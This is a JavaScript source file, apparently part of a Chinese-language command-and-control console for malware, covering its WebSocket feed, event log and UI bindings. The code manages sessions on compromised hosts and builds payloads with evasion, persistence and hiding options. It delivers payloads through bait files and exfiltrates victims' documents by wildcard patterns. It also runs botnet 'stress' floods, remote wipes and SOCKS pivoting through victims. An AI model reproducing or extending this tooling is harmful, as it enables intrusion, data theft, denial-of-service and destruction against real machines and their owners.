// 倚天剑控制台 · WebSocket/事件/启动/绑定/压测面板/抽屉（自 console.js 拆分，1.1.1）
/* ---------------------------------------------------------- WebSocket -- */
function setWsState(txt, cls) {
  const el = $("ws-state");
  if (!el) return;
  el.textContent = txt;
  el.className = "stat" + (cls ? " " + cls : "");
}

function connectWs() {
  const proto = location.protocol === "https:" ? "wss" : "ws";
  const ws = new WebSocket(proto + "://" + location.host + "/ws?token=" +
                           encodeURIComponent(S.token));
  S.ws = ws;
  ws.onopen = () => setWsState("WS 已连接", "live");
  ws.onclose = () => {
    setWsState("WS 断开", "dead");
    if (S.token) setTimeout(connectWs, 3000);
  };
  ws.onmessage = ev => {
    let m;
    try { m = JSON.parse(ev.data); } catch (e) { return; }
    const k = m.kind, d = m.data || {};
    if (k === "session_new" || k === "session_lost" || k === "session_update") {
      refresh().catch(() => {});
    }
    if (k === "task_output" && d.data) {
      // screenshot 的 output 是 PNG 原始字节，服务端 _jsonable() 转成 base64。
      // 原样落屏会出现 1.7 MB 的 base64 乱码，且 pollTask 还会再贴一次 <img>。
      // 二进制任务跳过文本通道，交给 pollTask 的 data URI 渲染。
      const isBin = typeof d.data === "string" && d.data.length > 4096 &&
                    /^[A-Za-z0-9+/=\r\n]+$/.test(d.data.slice(0, 200));
      if (!isBin) term(esc(typeof d.data === "string" ? d.data : "[二进制]"));
    }
    if (k === "task_done") {
      term('<span class="sys">— 任务 #' + d.task_id + " 结束 —</span>");
      if (S.tab === "tasks") loadTasks();
    }
    pushEvent(k, d);
    if (typeof deskOnEvent === "function") deskOnEvent(k, d);
    if (typeof opsOnEvent === "function") opsOnEvent(k, d);
  };
}

/* 事件流。心跳类（hello / ping / beat）压暗显示，会话与任务事件保持正常亮度。 */
const EVENT_NOISE = new Set(["hello", "ping", "beat", "heartbeat", "pong"]);

function pushEvent(k, d) {
  const el = $("events");
  const t = new Date().toLocaleTimeString();
  const line = document.createElement("div");
  let brief = "";
  if (k === "session_new") brief = (d.username || "?") + "@" + (d.hostname || "?");
  else if (k === "session_lost") brief = d.id + " " + (d.reason || "");
  else if (k === "task_new") brief = "#" + d.task_id + " " + d.cmd;
  else if (k === "task_done") brief = "#" + d.task_id + " status=" + d.status;
  else brief = JSON.stringify(d).slice(0, 80);
  const noise = EVENT_NOISE.has(k) ? " noise" : "";
  line.innerHTML =
    '<span class="k' + noise + '">' + esc(k) + "</span>" +
    '<span class="t">' + esc(t) + "</span>" +
    '<span class="msg">' + esc(brief) + "</span>";
  // 长事件被 CSS 省略号截断，挂 title 让悬停可看全文
  line.title = k + " " + t + " " + brief;
  el.insertBefore(line, el.firstChild);
  while (el.children.length > 60) el.removeChild(el.lastChild);
  // 条数读数只数非噪音事件，否则心跳会把数字冲到 60
  const cnt = $("ev-cnt");
  if (cnt) {
    const real = [...el.children].filter(c => {
      const kk = c.querySelector(".k");
      return kk && !kk.classList.contains("noise");
    }).length;
    cnt.textContent = real ? real + " 条" : "";
  }
}

/* 事件游标推进 + 会话列表兜底刷新。
 *
 * 为什么不能只靠 WebSocket：会话列表原先只在 WS 的 session_new /
 * session_lost / session_update 事件里刷新。WS 一旦断开（Cloudflare 空闲
 * 超时、手机切网、休眠唤醒），这里只是把状态灯点亮成「WS 断开」，
 * 而列表就冻在断开那一刻，新上线的机器看不到、掉线的机器还挂着绿灯。
 * 操作员看到的现象是「载荷明明在跑，面板上什么都没有」。
 *
 * 所以这里顺带每 15 秒拉一次 /api/sessions。事件接口本身仍然是每 4 秒
 * 打一次（它很轻，只推游标），会话接口按 15 秒节流，避免和 WS 正常时
 * 重复刷屏。
 */
let lastSessPull = 0;

async function pollEvents() {
  try {
    const j = await api("/api/events?since=" + S.since);
    (j.events || []).forEach(e => {
      if (e.id > S.since) S.since = e.id;
    });
  } catch (e) {}
  const now = Date.now();
  if (now - lastSessPull > 15000) {
    lastSessPull = now;
    refresh().catch(() => {});
  }
  setTimeout(pollEvents, 4000);
}

function boot() {
  refresh().catch(e => term('<span class="err">' + esc(e.message) + "</span>"));
  connectWs();
  pollEvents();
  loadPayloads();
  if (typeof loadReuseBuilds === "function") loadReuseBuilds();
  // 回连地址候选和真实端口都靠 /api/env 拿，而它需要 token。
  // 页面加载时那次 loadHosts() 跑在登录之前，必然 401，
  // 候选列表就是空的——以前得手动刷新一次页面才正常。
  // 登录成功后 boot() 会再跑一遍，这里必须重新拉。
  loadHosts().then(refreshFixedOneliner).catch(refreshFixedOneliner);
  // 首屏渲染一次配置摘要，进控制台就能看到当前预设的实际参数
  try { renderSummary(); } catch (e) {}
}

/* ------------------------------------------------------------ 绑定 -- */
$("go").onclick = login;
$("tok").onkeydown = e => { if (e.key === "Enter") login(); };
$("logout").onclick = logout;
$("refresh").onclick = () => refresh().catch(() => {});
$("send").onclick = runCmd;
/* 输入行的键盘处理。
   Enter 执行；↑↓ 翻历史（光标不在首/末时优先移动光标，避免打断改长命令）；
   Tab 补全；Esc 清空当前输入；Ctrl+K 开面板。 */
$("cmd").onkeydown = e => {
  if (e.key === "Enter") { e.preventDefault(); runCmd(); return; }
  if (e.key === "Tab") { e.preventDefault(); complete(); return; }
  if (e.key === "Escape") {
    if ($("cmd").value) { $("cmd").value = ""; hideTabHint(); }
    else closePalette();
    return;
  }
  if (e.key === "k" && (e.ctrlKey || e.metaKey)) {
    e.preventDefault();
    if ($("palette").classList.contains("on")) closePalette(); else openPalette();
    return;
  }
  if (e.key === "ArrowUp" || e.key === "ArrowDown") {
    const h = loadHist();
    if (!h.length) return;
    if (S.hi === undefined || S.hi === null) S.hi = h.length;
    // 输入框里已经有半截内容且光标不在两端时，方向键交给浏览器做光标移动
    const inp = $("cmd");
    const atEdge = e.key === "ArrowUp"
      ? inp.selectionStart === 0
      : inp.selectionStart === inp.value.length;
    if (inp.value && !atEdge && S.hi === h.length) return;
    e.preventDefault();
    if (e.key === "ArrowUp") {
      S.hi = Math.max(0, S.hi - 1);
      inp.value = h[S.hi] || "";
    } else {
      S.hi = Math.min(h.length, S.hi + 1);
      inp.value = S.hi >= h.length ? "" : h[S.hi];
    }
    const n = inp.value.length;
    inp.setSelectionRange(n, n);
    hideTabHint();
    return;
  }
  // 开始手打就收起补全提示，免得挡住
  if (e.key.length === 1) hideTabHint();
};

$("pal-q").oninput = () => {
  renderPalette($("pal-q").value);
  const n = $("pal-body").querySelectorAll(".pit").length;
  $("pal-count").textContent = n + " 条";
};
$("pal-q").onkeydown = e => {
  if (e.key === "Escape") { e.preventDefault(); closePalette(); return; }
  if (e.key === "Enter") {
    // 回车直接取第一条，键盘流不用摸鼠标
    const first = $("pal-body").querySelector(".pit");
    if (first) first.click();
    return;
  }
};
$("palette").onclick = e => { if (e.target.id === "palette") closePalette(); };
document.addEventListener("keydown", e => {
  if (e.key === "Escape" && $("palette").classList.contains("on")) closePalette();
});
$("build").onclick = doBuild;

document.querySelectorAll("#tabs button").forEach(b => {
  b.onclick = () => switchTab(b.dataset.tab);
});
document.querySelectorAll("#rtabs button").forEach(b => {
  b.onclick = () => switchRTab(b.dataset.rtab);
});

$("b-lang").onchange = () => {
  syncLangFields();
  updateNameHint();
  scheduleFixedOneliner();
};
$("b-name").oninput = updateNameHint;
$("b-name").onchange = () => scheduleFixedOneliner();
document.querySelectorAll("#presets button").forEach(b => {
  b.onclick = () => applyPreset(b.dataset.preset);
});
// 摘要跟随所有影响产物的字段。漏绑一个就会显示过期配置，比不显示更糟。
["b-host", "b-port", "b-tr", "b-mode", "b-sleep", "b-jitter", "b-pm"]
  .forEach(id => { const e = $(id); if (e) { e.onchange = () => {
    // 传输切到 dns 才需要显示 DNS 域，显隐必须跟着一起走
    if (id === "b-tr") syncLangFields();
    renderSummary();
    scheduleFixedOneliner();
  }; e.oninput = renderSummary; } });
["b-pack", "b-autopersist", "b-autohide", "b-evasion", "b-evasion-strict"]
  .forEach(id => { const e = $(id); if (e) e.onchange = () => { renderSummary(); scheduleFixedOneliner(); }; });
["b-pkg", "b-label", "b-dns"].forEach(id => {
  const e = $(id); if (e) e.onchange = () => scheduleFixedOneliner();
});
const ADV_JSON = { "b-endpoints": ["端点", "array"], "b-rhythm": ["节律", "object"],
                   "b-mesh": ["Mesh", "object"] };
Object.keys(ADV_JSON).forEach(id => {
  const e = $(id);
  if (!e) return;
  e.oninput = renderSummary;
  e.onblur = () => {
    try { advJsonValue(id, ADV_JSON[id][0], ADV_JSON[id][1]); }
    catch (err) { toast(err.message, true); }
    renderSummary();
  };
});
const _reuseSel = $("b-reuse");
if (_reuseSel) _reuseSel.onchange = () => { renderSummary(); scheduleFixedOneliner(); };
$("fs-mode").onclick = () => {
  setFsMode(S.fsMode === "local" ? "remote" : "local");
};

$("fs-go").onclick = () => loadFiles($("fs-path").value.trim());
$("fs-path").onkeydown = e => {
  if (e.key === "Enter") loadFiles($("fs-path").value.trim());
};
$("fs-up").onclick = () => loadFiles(parentPath(S.fsPath));
$("fs-home").onclick = () => loadFiles(S.fsHome || "");
$("fs-upload").onclick = () => $("fs-file").click();
$("fs-file").onchange = () => {
  if ($("fs-file").files.length) uploadFiles(Array.from($("fs-file").files));
  $("fs-file").value = "";
};
$("fs-mkdir").onclick = async () => {
  if (!S.cur) return;
  const n = prompt("新目录名：");
  if (!n) return;
  try {
    const j = await api("/api/task", {method: "POST",
      body: {session: S.cur, cmd: "mkdir", args: {path: joinPath(S.fsPath, n)}}});
    await waitTask(j.task_id);
    loadFiles(S.fsPath);
  } catch (e) { $("fs-info").textContent = "失败: " + e.message; }
};
$("fs-grab").onclick = async () => {
  if (!S.cur) { $("fs-info").textContent = "先选择会话"; return; }
  if (typeof currentTrack === "function" && currentTrack() === "android") {
    const path = prompt("要打包的 Android 文件或目录路径：", S.fsPath || ".");
    if (!path) return;
    $("fs-info").textContent = "打包中（Android 端压缩并回传）…";
    try {
      const j = await api("/api/grab", {method: "POST",
        body: {session: S.cur, root: path, patterns: "", max_mb: 50}});
      $("fs-info").innerHTML = "已打包 " + (j.count || "?") + " 个文件 → " +
        esc(j.name) + " (" + fmtSize(j.size) + ') <a href="#" id="fs-goto-loot" ' +
        'style="color:var(--acc)">去看看</a>';
      const a = $("fs-goto-loot");
      if (a) a.onclick = (ev) => { ev.preventDefault(); setFsMode("local"); };
    } catch (e) {
      $("fs-info").textContent = "打包失败: " + e.message;
    }
    return;
  }
  const pats = prompt("要打包的文件通配符（分号分隔）：", "*.docx;*.xlsx;*.pdf");
  if (!pats) return;
  $("fs-info").textContent = "打包中（目标机压缩 + 回传，可能需要几分钟）…";
  try {
    const j = await api("/api/grab", {method: "POST",
      body: {session: S.cur, patterns: pats, root: S.fsPath, max_mb: 50}});
    $("fs-info").innerHTML = "已打包 " + (j.count || "?") + " 个文件 → " +
      esc(j.name) + " (" + fmtSize(j.size) + ') <a href="#" id="fs-goto-loot" ' +
      'style="color:var(--acc)">去看看</a>';
    const a = $("fs-goto-loot");
    if (a) a.onclick = (ev) => { ev.preventDefault(); setFsMode("local"); };
  } catch (e) {
    $("fs-info").textContent = "打包失败: " + e.message;
  }
};

$("fs-collect").onclick = async () => {
  if (!S.cur) { $("fs-info").textContent = "先选择会话"; return; }
  $("fs-info").textContent = "采集中（约 10~40 秒）…";
  try {
    const j = await api("/api/collect", {method: "POST",
      body: {session: S.cur, scope: "all", save: true}});
    const who = (j.report && j.report.hostname) ? j.report.hostname : "目标机";
    $("fs-info").textContent = "已收集 " + who + (j.saved ? " → 回收区 " + j.saved : "（未落盘）");
    if (S.tab === "files") loadFiles("");
  } catch (e) {
    const msg = String(e.message || "");
    if (!/未知命令|unknown|不支持|payload_too_old|not support/i.test(msg)) {
      $("fs-info").textContent = "采集失败: " + msg;
      return;
    }
    // 旧载荷没有 collect 命令：退回 sysinfo 文本输出并明确提示未落盘
    $("fs-info").textContent = "当前载荷不支持结构化 collect，改用 sysinfo（不落盘）…";
    try {
      const j = await api("/api/task", {method: "POST",
        body: {session: S.cur, cmd: "sysinfo", args: {}}});
      const t = await waitTask(j.task_id, 60000);
      $("fs-info").textContent = "sysinfo 结果见终端（" +
        (t.status === 2 ? "成功" : "失败") + "，未落盘 recon JSON）";
      if (t.output) term(esc(t.output), "sys");
    } catch (e2) { $("fs-info").textContent = "失败: " + e2.message; }
  }
};

// 拖拽上传（整个文件表格作为投放区）
const fsBody = $("fs-body");
fsBody.addEventListener("dragover", e => {
  e.preventDefault();
  fsBody.classList.add("drop-on");
});
fsBody.addEventListener("dragleave", () => fsBody.classList.remove("drop-on"));
fsBody.addEventListener("drop", e => {
  e.preventDefault();
  fsBody.classList.remove("drop-on");
  if (e.dataTransfer.files.length) {
    uploadFiles(Array.from(e.dataTransfer.files));
  }
});

document.querySelectorAll("#dv-src button").forEach(function (b) {
  b.onclick = () => setDeliverSrc(b.dataset.src);
});
$("dv-show-junk").onchange = renderPayloadOptions;
$("dv-exe").onchange = updatePickHint;
$("dv-build").onclick = doDeliver;
$("dv-upload").onclick = doUploadPayload;
$("dv-bait-up").onclick = () => $("dv-bait-file").click();
$("dv-bait-file").onchange = doUploadBait;
$("dv-file").onchange = function () {
  const f = $("dv-file").files[0];
  $("dv-up-hint").textContent = f
    ? "已选 " + f.name + "（" + fmtSize(f.size) + "），点「上传到服务器」。"
    : "上传后会自动出现在②下面，可直接生成。";
};
$("tk-refresh").onclick = loadTasks;
$("tk-all").onchange = loadTasks;
$("pv-set").onclick = () => setPivot($("pv-sess").value);
$("pv-clear").onclick = () => setPivot("");

/* ---- 压测面板 ---- */
document.querySelectorAll("#st-kinds button").forEach(b => {
  b.onclick = () => stKind(b.dataset.kind);
});
["st-threads", "st-sec", "st-pps"].forEach(id => {
  $(id).oninput = stCalc;
});
$("st-all").onchange = () => {
  const on = $("st-all").checked;
  document.querySelectorAll("#st-pickers input[type=checkbox]")
    .forEach(el => { el.checked = on; });
  $("st-pick-info").textContent =
    S.sessions.filter(s => s.alive).length + " 台在线，已选 " + stPicked().size + " 台";
  stCalc();
};
$("st-none").onclick = () => {
  document.querySelectorAll("#st-pickers input[type=checkbox]")
    .forEach(el => { el.checked = false; });
  $("st-all").checked = false;
  stCalc();
};
$("st-go").onclick = doStress;
$("wp-go").onclick = doWipe;
$("st-stop").onclick = () => {
  $("st-body").innerHTML = '<div class="empty">已重置面板（目标机上的任务仍按自己的 sec 参数跑到点）</div>';
  $("st-sum").textContent = "尚未开始";
  $("st-go").disabled = false;
};
$("pv-test").onclick = testPivot;
$("pv-copycurl").onclick = () => {
  const txt = $("pv-usage").textContent;
  navigator.clipboard.writeText(txt).then(
    () => { $("pv-result").textContent = "已复制到剪贴板"; },
    () => { $("pv-result").textContent = "复制失败，手动选中复制"; });
};

// 一键复制：地址 / 账号 / 密码 / 端口拼成可直接粘贴的配置
$("pv-copyall").onclick = () => {
  const p = S._pv || {};
  const txt = [
    "SOCKS5 代理配置",
    "  地址: " + (p.host || "-"),
    "  端口: " + (p.port || "-"),
    "  类型: SOCKS5（勾选「代理 DNS」/ socks5-hostname）",
    "  账号: " + (p.user || "（无）"),
    "  密码: " + (p.pass || "（无）"),
    "",
    "curl 示例: " + $("pv-usage").textContent,
  ].join("\n");
  navigator.clipboard.writeText(txt).then(
    () => { $("pv-tunnel-result").innerHTML =
      '<span class="ok">已复制</span> · 直接粘到浏览器代理插件里'; },
    () => { $("pv-tunnel-result").textContent = "复制失败，手动选中复制"; });
};

// 查服务端 SOCKS 到底起没起、绑在哪，这是「跳板用不了」的第一诊断点
$("pv-socksstatus").onclick = async () => {
  const el = $("pv-tunnel-result");
  el.textContent = "检查中…";
  try {
    const j = await api("/api/pivot");
    const port = j.port || 0;
    const bind = j.bind || "127.0.0.1";
    if (!port) {
      el.innerHTML = '<span class="bad">服务端没开 SOCKS</span> · 重启时加 --socks 1080';
      return;
    }
    const localOnly = (bind === "127.0.0.1" || bind === "localhost" || bind === "::1");
    const hasAuth = !!(j.user && j.pass);
    if (localOnly) {
      el.innerHTML = '服务端 SOCKS <span class="ok">已监听 ' + esc(bind) + ":" + port + "</span>" +
        ' · <b>只绑回环</b>，外网连不上。要直连请把 systemd 的 --socks-bind 改成 0.0.0.0 后重启。';
    } else {
      el.innerHTML = '服务端 SOCKS <span class="ok">已监听 ' + esc(bind) + ":" + port + "</span>" +
        " · 公网可连" +
        (hasAuth ? ' · <span class="ok">认证已启用</span>'
                 : ' · <span class="bad">无认证，任何人可白嫖，尽快配密码</span>');
    }
  } catch (e) {
    el.innerHTML = '<span class="bad">' + esc(e.message) + "</span>";
  }
};

renderKinds();
setDeliverKind("iso");
syncDeliverFields();
applyPreset("quick");
bindCombo("b-host-box", "b-host");
bindCombo("dv-host-box", "dv-host");
// 这里不拉 /api/env：此刻还没登录，必然 401，候选一定是空的。
// 真正的首次拉取在 boot() 里，登录成功后才会执行。
loadPayloads();
renderChips();
renderPalette("");

/* ---- 窄屏抽屉 ---- */
function closeDrawers() {
  $("left-col").classList.remove("open");
  $("right-col").classList.remove("open");
  $("scrim").classList.remove("on");
}
function toggleDrawer(id) {
  const el = $(id);
  const on = !el.classList.contains("open");
  closeDrawers();
  if (on) { el.classList.add("open"); $("scrim").classList.add("on"); }
}
$("l-toggle").onclick = () => toggleDrawer("left-col");
$("r-toggle").onclick = () => toggleDrawer("right-col");
$("scrim").onclick = closeDrawers;
window.addEventListener("keydown", e => { if (e.key === "Escape") closeDrawers(); });

if (S.token) {
  api("/api/ping").then(() => {
    $("login").style.display = "none";
    boot();
  }).catch(() => { logout(); });
}
